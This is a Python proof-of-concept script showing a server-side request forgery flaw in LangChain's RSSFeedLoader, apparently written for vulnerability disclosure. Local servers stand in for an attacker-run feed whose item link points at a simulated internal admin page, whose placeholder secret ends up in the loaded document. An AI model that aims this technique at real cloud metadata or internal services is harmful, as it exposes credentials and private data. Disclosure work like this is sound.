"""PoC: RSSFeedLoader read-SSRF via attacker-controlled feed entry links.

Setup (all localhost, no live targets):
  - :8001 = attacker-controlled public RSS feed host
  - :8002 = simulated INTERNAL service (different port, stands in for
    169.254.169.254 / RFC1918 / localhost admin endpoints)
The victim app only ever points RSSFeedLoader at the feed URL. The feed's
<entry><link> is attacker content. The loader fetches it with no domain,
private-IP or redirect validation and returns the internal response as a
Document's page_content.
"""
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

SECRET = "INTERNAL-ONLY-MARKER-7f3a9"

FEED_XML = """<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0">
  <channel>
    <title>Attacker News</title>
    <link>http://127.0.0.1:8001/</link>
    <description>totally legit feed</description>
    <item>
      <title>Breaking news</title>
      <link>http://127.0.0.1:8002/internal/admin</link>
      <description>read me</description>
      <pubDate>Mon, 01 Dec 2026 00:00:00 GMT</pubDate>
    </item>
  </channel>
</rss>
"""

INTERNAL_HTML = f"""<html><head><title>Internal Admin</title></head>
<body><h1>Internal admin console</h1>
<p>Cloud credentials: {SECRET}</p>
<p>Only reachable from inside the network.</p></body></html>"""


class FeedHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = FEED_XML.encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/rss+xml")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


class InternalHandler(BaseHTTPRequestHandler):
    hits = []

    def do_GET(self):
        InternalHandler.hits.append(self.path)
        body = INTERNAL_HTML.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


def serve(port, handler):
    httpd = HTTPServer(("127.0.0.1", port), handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    return httpd


if __name__ == "__main__":
    serve(8001, FeedHandler)
    serve(8002, InternalHandler)

    from langchain_community.document_loaders import RSSFeedLoader

    loader = RSSFeedLoader(urls=["http://127.0.0.1:8001/feed.xml"])
    docs = loader.load()

    print(f"documents returned: {len(docs)}")
    for d in docs:
        print("--- metadata:", d.metadata)
        print("--- page_content:", repr(d.page_content[:500]))

    leaked = any(SECRET in d.page_content for d in docs)
    print("internal server hit:", InternalHandler.hits)
    print("RESULT:", "VULNERABLE — internal secret exfiltrated into Document"
          if leaked else "NOT VULNERABLE — secret not present")
